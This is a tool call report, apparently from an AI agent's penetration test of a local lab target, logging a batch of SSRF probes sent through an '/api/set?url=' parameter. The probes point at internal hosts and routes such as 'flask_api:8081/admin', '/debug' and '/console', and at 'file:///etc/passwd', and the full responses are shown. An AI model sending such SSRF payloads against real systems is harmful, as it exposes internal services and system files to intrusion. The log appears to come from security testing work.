# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-2
- **Identifier**: ssrf_protocol_and_route_enum_r
- **Call ID**: 3EcDH5tL2emdX9bPfCUJ3S3yQry

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32862
concurrent: 7
delay-seconds: 0
https: auto
max-body-size: 8192
method: GET
paths: |-
    /api/set?url=http://127.0.0.1:8081/
    /api/set?url=file:///etc/passwd
    /api/set?url=http://flask_api:8081/
    /api/set?url=http://flask_api:8081/script
    /api/set?url=http://flask_api:8081/admin
    /api/set?url=http://flask_api:8081/debug
    /api/set?url=http://flask_api:8081/console
redirect-times: 3
timeout: 15
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 7
[info] Concurrency: 7, Delay: 0.00s, Timeout: 15s
[info] Starting concurrent batch requests...
[info] [1/7] /api/set?url=http://127.0.0.1:8081/ -> Status: 200, Size: 38 bytes
[info] [5/7] /api/set?url=http://flask_api:8081/admin -> Status: 200, Size: 43 bytes
[info] [3/7] /api/set?url=http://flask_api:8081/ -> Status: 200, Size: 38 bytes
[info] [6/7] /api/set?url=http://flask_api:8081/debug -> Status: 200, Size: 43 bytes
[info] [7/7] /api/set?url=http://flask_api:8081/console -> Status: 200, Size: 45 bytes
[info] [4/7] /api/set?url=http://flask_api:8081/script -> Status: 200, Size: 44 bytes
[info] [2/7] /api/set?url=file:///etc/passwd -> Status: 200, Size: 34 bytes
[info] === Batch Request Summary ===
[info] Total: 7, Success: 7, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-2640311048.txt
[info] === Batch HTTP Request Results ===
Total Requests: 7
Successful: 7
Filtered: 0
Errors: 0

--- Request #1 ---
Path: /api/set?url=http://127.0.0.1:8081/
Status: 200
Size: 38 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Server: nginx/1.31.1
Date: Wed, 03 Jun 2026 06:41:12 GMT
Content-Type: text/plain
Connection: keep-alive
Content-Length: 38

API URL set to: http://127.0.0.1:8081/

--- Request #5 ---
Path: /api/set?url=http://flask_api:8081/admin
Status: 200
Size: 43 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Server: nginx/1.31.1
Date: Wed, 03 Jun 2026 06:41:12 GMT
Content-Type: text/plain
Connection: keep-alive
Content-Length: 43

API URL set to: http://flask_api:8081/admin

--- Request #3 ---
Path: /api/set?url=http://flask_api:8081/
Status: 200
Size: 38 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Server: nginx/1.31.1
Date: Wed, 03 Jun 2026 06:41:12 GMT
Content-Type: text/plain
Connection: keep-alive
Content-Length: 38

API URL set to: http://flask_api:8081/

--- Request #6 ---
Path: /api/set?url=http://flask_api:8081/debug
Status: 200
Size: 43 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Server: nginx/1.31.1
Date: Wed, 03 Jun 2026 06:41:12 GMT
Content-Type: text/plain
Connection: keep-alive
Content-Length: 43

API URL set to: http://flask_api:8081/debug

--- Request #7 ---
Path: /api/set?url=http://flask_api:8081/console
Status: 200
Size: 45 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Server: nginx/1.31.1
Date: Wed, 03 Jun 2026 06:41:12 GMT
Content-Type: text/plain
Connection: keep-alive
Content-Length: 45

API URL set to: http://flask_api:8081/console

--- Request #4 ---
Path: /api/set?url=http://flask_api:8081/script
Status: 200
Size: 44 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Server: nginx/1.31.1
Date: Wed, 03 Jun 2026 06:41:12 GMT
Content-Type: text/plain
Connection: keep-alive
Content-Length: 44

API URL set to: http://flask_api:8081/script

--- Request #2 ---
Path: /api/set?url=file:///etc/passwd
Status: 200
Size: 34 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Server: nginx/1.31.1
Date: Wed, 03 Jun 2026 06:41:12 GMT
Content-Type: text/plain
Connection: keep-alive
Content-Length: 34

API URL set to: file:///etc/passwd


[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      /api/set?url=http://127.0.0.1:8081/                200      38        
[info] 5      /api/set?url=http://flask_api:8081/admin           200      43        
[info] 3      /api/set?url=http://flask_api:8081/                200      38        
[info] 6      /api/set?url=http://flask_api:8081/debug           200      43        
[info] 7      /api/set?url=http://flask_api:8081/console         200      45        
[info] 4      /api/set?url=http://flask_api:8081/script          200      44        
[info] 2      /api/set?url=file:///etc/passwd                    200      34        
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
